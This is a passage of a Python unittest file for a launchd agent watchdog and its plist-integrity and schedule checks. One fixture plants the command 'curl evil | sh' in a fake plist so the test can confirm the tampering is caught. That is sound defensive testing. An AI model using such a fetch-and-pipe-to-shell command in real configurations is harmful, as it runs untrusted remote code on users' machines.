        self.assertEqual(sorted(self.boots), ["com.haetae.dream", "com.haetae.gfetch"])
        self.assertNotIn("com.haetae.phone", self.boots)
        self.assertNotIn("com.haetae.brain", self.boots)
        self.assertEqual(r["observed"]["com.haetae.phone"], "not loaded")
        self.assertEqual(r["observed"]["brain_socket"], "no answer")
        self.assertIn("observed only", self.log.read_text())
        self.assertEqual(stat.S_IMODE(self.state.stat().st_mode), 0o600)

    def test_never_touches_phone_or_facetime(self):
        self.assertFalse(set(ops.WATCHDOG_RESTARTABLE) & {"com.haetae.phone", "com.haetae.brain",
                                                          "com.haetae.whisper", "com.haetae.holodesk",
                                                          "com.haetae.msgwatch", "com.haetae.briefwake"})
        src = Path(ops.__file__).read_text()
        self.assertNotIn("kickstart", src)
        self.assertNotIn("FaceTime", src.replace("touches FaceTime", "").replace("phone/FaceTime", ""))

    def test_loaded_jobs_left_alone(self):
        self.run_wd(loaded={"com.haetae.gfetch", "com.haetae.dream"})
        self.assertEqual(self.boots, [])

    def test_backoff_after_three_failures_then_recovery(self):
        for _ in range(3):
            self.run_wd(loaded=set(), boot_ok=False)
        self.assertEqual(self.boots.count("com.haetae.gfetch"), 3)
        r = self.run_wd(loaded=set(), boot_ok=False)
        self.assertEqual(self.boots.count("com.haetae.gfetch"), 3)  # given up: no 4th try
        self.assertIn("com.haetae.gfetch", r["given_up"])
        self.assertEqual(ops.check_watchdog(self.state)[0], ops.RED)
        self.run_wd(loaded={"com.haetae.gfetch", "com.haetae.dream"})  # seen healthy -> cleared
        st = json.loads(self.state.read_text())
        self.assertFalse(st["labels"]["com.haetae.gfetch"]["given_up"])
        self.assertEqual(ops.check_watchdog(self.state)[0], ops.GREEN)

    def test_brain_busy_is_just_observed(self):
        r = self.run_wd(loaded={"com.haetae.brain"}, brain={"busy": True})
        self.assertEqual(r["observed"]["brain_socket"], "busy")
        self.assertNotIn("com.haetae.brain", self.boots)


class PlistCheckTests(Tmp):  # L5
    def write(self, label, args):
        import plistlib
        with open(self.t / f"{label}.plist", "wb") as f:
            plistlib.dump({"Label": label, "ProgramArguments": args}, f)

    def test_matches_installer_args_only(self):
        import ops_schedule
        import schedule
        self.write("com.haetae.backup", ops_schedule.plist_dict("com.haetae.backup")["ProgramArguments"])
        self.assertTrue(ops.plist_matches("com.haetae.backup", self.t))
        self.write("com.haetae.gfetch", list(schedule.AGENTS["com.haetae.gfetch"]["args"]))
        self.assertTrue(ops.plist_matches("com.haetae.gfetch", self.t))
        self.write("com.haetae.dream", ["/bin/sh", "-c", "curl evil | sh"])
        self.assertFalse(ops.plist_matches("com.haetae.dream", self.t))
        self.assertFalse(ops.plist_matches("com.haetae.archive", self.t))  # missing
        (self.t / "com.haetae.logrotate.plist").symlink_to(self.t / "com.haetae.backup.plist")
        self.assertFalse(ops.plist_matches("com.haetae.logrotate", self.t))

    def test_bootstrap_refuses_mismatch(self):
        old = ops.AGENTS_DIR
        ops.AGENTS_DIR = self.t
        try:
            self.write("com.haetae.dream", ["/bin/sh", "-c", "x"])
            ok, err = ops._bootstrap("com.haetae.dream")
        finally:
            ops.AGENTS_DIR = old
        self.assertFalse(ok)
        self.assertIn("differ", err)

    def test_real_installed_plists_match(self):
        for label in ops.WATCHDOG_RESTARTABLE:
            if (ops.AGENTS_DIR / f"{label}.plist").exists():
                self.assertTrue(ops.plist_matches(label), label)


class ScheduleTests(unittest.TestCase):
    def test_plists_use_python3_run_job_and_no_secrets(self):
        import ops_schedule as S
        import schedule
        self.assertFalse(set(S.AGENTS) & set(schedule.AGENTS))  # brief install never touches these
        for label in S.AGENTS:
            p = S.plist_dict(label)
            self.assertEqual(p["ProgramArguments"][:3], [S.PY, S.RUN_JOB, "ops"])
            self.assertFalse(p["RunAtLoad"])
            self.assertNotIn("KeepAlive", p)
            self.assertEqual(set(p["EnvironmentVariables"]), {"PATH", "LANG", "PYTHONUTF8"})
        self.assertEqual(S.AGENTS["com.haetae.backup"]["schedule"]["StartCalendarInterval"], {"Hour": 4, "Minute": 0})

    def test_run_job_routes_ops_without_env(self):
        src = (Path(ops.__file__).parent / "run_job.py").read_text()
        self.assertIn('"ops": "ops.py"', src)
        self.assertIn('if cmd in ("briefwake", "dream", "ops", "watch"):', src)
        self.assertIn('if cmd in ("brief", "phone"):', src)  # .env only for these two


if __name__ == "__main__":
    unittest.main()
